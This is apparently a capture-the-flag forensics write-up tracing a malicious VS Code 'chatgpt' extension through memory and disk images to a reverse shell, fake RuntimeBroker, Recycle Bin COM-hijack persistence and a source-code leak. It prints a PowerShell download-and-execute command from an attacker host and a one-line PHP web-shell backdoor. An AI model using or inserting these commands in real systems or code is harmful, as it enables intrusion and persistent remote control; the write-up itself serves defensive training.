# ReliableThreat

**Scenario**

> We have discovered a serious security breach involving the unauthorized exposure of our source code. An employee has been identified as a potential suspect in this incident. However, the employee strongly denies any involvement or downloading of external programs. We seek your expertise in digital forensic investigation to perform a comprehensive analysis, determine the root cause of the leak, and help us resolve the situation effectively.

**Provided files**

`ReliableThreat.zip` (MD5: `689d2f43336630bd322e0ca78813ac72`) contains:

| File | MD5 | Description |
|---|---|---|
| `Users.ad1` | `92a5014e3c2566fb37848036c4e7f429` | FTK Imager image of `C:\Users` |
| `memdump.dmp` | `9bb12cc4720335a59850ea31c6f71f6e` | Memory image |

The memory image shows what was running, the disk image shows what was left behind. We start with memory.


## What is the application that starts the suspicious chain of processes?

Before running any plugin we identify the image type and OS, so that we know which profile and symbols to expect.

```
file memdump.dmp
```

![file](images/ReliableThreat/01-file.png)

```
./vol.exe -f memdump.dmp windows.info
```

![windows info](images/ReliableThreat/02-windows-info.png)

It is a Windows crash dump (`WindowsCrashDump64Layer`), build 19041, which is Windows 10 20H1.

To find the start of the chain we look at the process list. Parent/child relations and start times are the quickest way to spot processes that do not belong together.

```
./vol.exe -f memdump.dmp windows.pslist
```

![pslist](images/ReliableThreat/03-pslist.png)

Many `Code.exe` processes are normal for VS Code. What stands out is that `Code.exe` (PID 1612) spawned a `cmd.exe` (PID 4196), which spawned a `RuntimeBroker.exe` (PID 1224), which spawned another `cmd.exe` (PID 9008):

```
Code.exe (1612) → cmd.exe (4196) → RuntimeBroker.exe (1224) → cmd.exe (9008)
```

A code editor does not normally start a command shell on its own, and `RuntimeBroker.exe` is a system process that is started by `svchost.exe`, not by `cmd.exe`. The genuine instance in the list (PID 8908) has PID 788 (`svchost.exe`) as its parent, so PID 1224 is a fake.

**Answer:** `Code.exe`


## Provide the full path of the malicious file used to gain initial access.

The chain starts in VS Code, so the code that made it do this most likely came from something VS Code loads, such as an extension. A file scan of the memory image lists the files known to the system, including ones that are no longer on disk, so we filter it for `vscode`.

```
./vol.exe -f memdump.dmp windows.filescan | grep vscode
```

![filescan vscode](images/ReliableThreat/04-filescan-vscode.png)

Most hits are well-known extensions. The exception is `0xs1rx58d3v.chatgpt-b0t-0.0.1` with its `extension.js`. A suspicious name is not proof, so we dump the file and read it.

```
./vol.exe -f memdump.dmp windows.dumpfile --virtaddr=0x850cd2e704f0
```

![dumpfile extension](images/ReliableThreat/05-dumpfile-extension.png)

The dumped file is `file.0x850cd2e704f0.0x850ccff34d90.DataSectionObject.extension.js.dat`. It presents itself as a chatbot, but contains an obfuscated block that has nothing to do with chatting.

![extension js](images/ReliableThreat/06-extension-js.png)

**Answer:** `C:\Users\User2\.vscode\extensions\0xs1rx58d3v.chatgpt-b0t-0.0.1\extension.js`


## What user input, when executed, will run the malicious code?

The obfuscated block sits in the branch that checks the user's message. It runs when the message contains `help`.

**Answer:** `help`


## What are the hostname and port used to establish a reverse shell?

The block is obfuscated, so the connection details are not readable. We deobfuscate it with https://deobfuscate.relative.im.

![deobfuscated](images/ReliableThreat/07-deobfuscated.png)

The script opens a TCP connection to `6.tcp.eu.ngrok.io` on port `16587` and executes every command it receives. That is a reverse shell: the victim connects out to the attacker, which gets around inbound firewall rules.

**Answer:** `6.tcp.eu.ngrok.io:16587`


## What is the display name of the developer who created this malicious file?

Publisher information is stored in the extension's manifest, `package.json`. We find it with the same file scan, this time filtered for `chatgpt`.

![filescan chatgpt](images/ReliableThreat/08-filescan-chatgpt.png)

We take its virtual address, dump the file and read it.

![package json](images/ReliableThreat/09-package-json.png)

`publisher` is only the publisher ID. The display name is `publisherDisplayName`.

**Answer:** `0xS1rx58.D3V`


## What time was the malicious file released? (UTC)

The extension is no longer on the Marketplace, so the release date has to come from an archived copy. We use the Wayback Machine. For that we need the Marketplace URL, so we look at an existing extension and see that it follows `itemName={publisher}.{name}`.

![marketplace url](images/ReliableThreat/10-marketplace-url.png)

Both values are in the `package.json` from the last question.

![publisher name](images/ReliableThreat/11-publisher-name.png)

```
https://marketplace.visualstudio.com/items?itemName=0xS1rx58D3V.ChatGPT-B0T
```

The Wayback Machine has 3 captures of this URL.

![wayback captures](images/ReliableThreat/12-wayback-captures.png)

The first capture still shows the listing with the release date `7/23/2024 2:41:19 AM`. The page displays the time in the viewer's time zone. Mine is UTC+2, so the UTC time is 00:41:19.

![marketplace listing](images/ReliableThreat/13-marketplace-listing.png)

**Answer:** `2024-07-23 00:41:19`


## Provide the SID for the user who has been compromised.

Every process carries the SID of the user it runs as. We ask for the SID of PID 1612, the `Code.exe` that spawned the malicious `cmd.exe`.

```
./vol.exe -f memdump.dmp windows.getsid --pid=1612
```

![getsid](images/ReliableThreat/14-getsid.png)

The process runs as `User2`, which matches the profile the extension was installed in.

**Answer:** `S-1-5-21-1998887770-13753423-1649717590-1001`


## Provide the full path of the suspicious executable being run during the infection chain.

The fake `RuntimeBroker.exe` was started by `cmd.exe` (PID 4196). The command line of that `cmd.exe` shows what it was told to run.

```
./vol.exe -f memdump.dmp windows.cmdline --pid=4196
```

![cmdline](images/ReliableThreat/15-cmdline.png)

The real `RuntimeBroker.exe` lives in `C:\Windows\System32`. This one runs from `C:\Users\Public`, a folder every user can write to.

**Answer:** `C:\Users\Public\RuntimeBroker.exe`


## The threat actor has modified the Windows registry to include a new entry. This change ensures that whenever a legitimate component runs, it triggers the malicious process, allowing the threat actor to maintain control of the system. Specify the name of the legitimate component.

Persistence is something that survives a reboot, so we switch to the disk image and open it in FTK Imager. `RuntimeBroker.exe` is no longer in `C:\Users\Public`. Next to the leftovers there is a `temp.exe`: an executable with a generic name, in a folder every user can write to, created at 02:35:53, just after the second `cmd.exe` started.

![ftk public](images/ReliableThreat/16-ftk-public.png)

We export it and read its strings. `-d` limits the output to the initialized data sections.

```
strings -d temp.exe
```

![strings temp exe](images/ReliableThreat/17-strings-temp-exe.png)

The output contains a registry path, a PowerShell command and the string `open\command`. The last one is typical for shell verb hijacking, a persistence technique. To see how the strings are used, we open the file in Binary Ninja.

![binja rdata](images/ReliableThreat/18-binja-rdata.png)

The strings are used in `main`, where they are passed to the registry API (`RegOpenKeyExA`). Together they form one entry:

1. `SOFTWARE\Classes\CLSID\{645FF040-5081-101B-9F08-00AA002F954E}\shell`: base key. `{645FF040-...}` is the CLSID of the Recycle Bin.
2. `open\command`: suffix that is appended to the base key.
3. `C:\Windows\System32\WindowsPowerShell\v1.0\Powershell.exe -ExecutionPolicy Bypass -Command "(New-Object Net.WebClient).DownloadFile('http://s1rx.xyz/tmp.exe', 'C:\Windows\Temp\tmp.exe'); Start-Process 'C:\Windows\Temp\tmp.exe'"`: the value for the key.

The full key is `SOFTWARE\Classes\CLSID\{645FF040-5081-101B-9F08-00AA002F954E}\shell\open\command`, and its `(Default)` value is the PowerShell command. When someone opens the Recycle Bin, Explorer runs the `open` verb, and PowerShell downloads `tmp.exe` from `s1rx.xyz` and starts it. This keeps the attacker's access alive without a classic Run key. The technique is described by Hexacorn in [Beyond good ol' Run key, Part 78](https://www.hexacorn.com/blog/2018/05/28/beyond-good-ol-run-key-part-78-2/).

**Answer:** `Recycle Bin`


## Which MITRE technique corresponds to the previous action?

The entry hijacks the reference to a COM object (the Recycle Bin CLSID) in the registry. ATT&CK lists this as Component Object Model Hijacking.

https://attack.mitre.org/techniques/T1546/015/

**Answer:** `T1546.015`


## The threat actor has identified the location for all projects and manipulated one of the project files. Could you provide details about the malicious code that was added by the threat actor?

Source code is what was leaked, so we look for the projects in the disk image. They are in `C:\Users\User2\Desktop\Project`.

![ftk project](images/ReliableThreat/19-ftk-project.png)

Every project has a `.git` folder. That helps: Git can show every change made since the last commit, so a manipulated file shows up in a diff.

![ftk git](images/ReliableThreat/20-ftk-git.png)

We export the folder and run `git diff` in each project. The change is in `laravel-11.1.4`: a line was added to `public/index.php`, before the autoloader is loaded. `$_GET['s1']` is a request parameter, and the backticks execute its content as an operating system command. Whoever knows the parameter can run commands on the server that hosts the project.

![git diff](images/ReliableThreat/21-git-diff.png)

**Answer:** `` $testc = $_GET['s1']; echo `$testc`; ``
